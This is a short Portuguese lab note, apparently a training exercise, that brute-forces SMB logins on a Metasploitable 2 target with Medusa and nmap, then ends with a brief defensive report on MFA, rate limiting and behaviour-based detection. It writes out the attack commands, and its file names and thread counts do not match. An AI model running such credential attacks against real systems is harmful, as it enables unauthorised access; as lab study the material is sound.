# -Medusa_ataques_de_For-a_Bruta

# No  Metasploitable 2 para descobrir o IP
ip a

# Confirmar o SMB ativo do alvo 
nmap -p 139,445 -sV (IP coletado no metasploitable)

# Criar arquivos para o ataque
cat << EOF > user.txt
msfadmin
user
admin
EOF

cat << EOF > password.txt
msfadmin
user
123456
EOF

# Ataque força bruta com Medusa
# -M smbnt: móduloe especifico SMB; -t 4: theads paralelas; -f: para assim que encontrar a primeira credencial válida
medusa -h (IP do metasploitable) -U smb_user.txt -P password.txt -M smbnt -t 2 -f

# Credenciais encontradas vamos acessar 
smbclient -L (IP do metasploitable) -U msfadmin


#Relatorio//

Por que ainda importa:  a maioria das brechas reais continuam vindo de senhas fracas, ausencia de MFA. Frerramentas classivas como Medusa simulam exatamente o vetor mais comum do pentests reais

MFA como mitigação: O segundo fator interrompe a cadeia de ataque por isso brute force puro contra SMB

Limitação em interfaces Web modernas: SSO, ratep-limiting, CAPTCHA e WAFs fazem o brute force http muito mais lento e detectavel que o brute force em protocolos legados como SMB

IA no contexto: comportamento UEBA hoe em dia identifica padrões de tentativa e erro em tempo real o que reduz drasticamente a janela de sucesso de ataques 
